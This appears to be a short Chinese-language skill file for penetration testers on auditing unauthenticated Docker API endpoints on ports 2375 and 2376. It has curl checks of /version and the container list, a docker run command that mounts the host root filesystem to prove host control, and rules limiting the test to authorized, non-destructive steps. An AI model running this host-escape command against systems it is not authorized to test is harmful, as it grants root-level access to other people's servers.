---
name: docker-api
description: "Docker API 2375/2376 未授权审计"
---

# Docker API 未授权审计

- **先只读 `/version` 与容器清单**：区分 `2375` 明文与需客户端证书的 `2376`；只读能证实未授权就不起容器。
- **起容器必须 `--rm` 且记录 ID**：严禁 `prune` 或删除宿主已有容器/镜像。

```bash
curl -s -m 6 "http://<HOST>:<PORT>/version" | jq .
curl -s -m 6 "http://<HOST>:<PORT>/containers/json" | jq '.[] | {Id, Image, Names, State}'
# 授权允许且需验证宿主影响时（单次即删）：
docker -H tcp://<HOST>:<PORT> run --rm -v /:/hostfs:ro alpine chroot /hostfs id
```
- **判据**：`/version` 返回 `ApiVersion`/`Version` JSON 即未授权实证；容器执行返回宿主 `id` 才算可控。

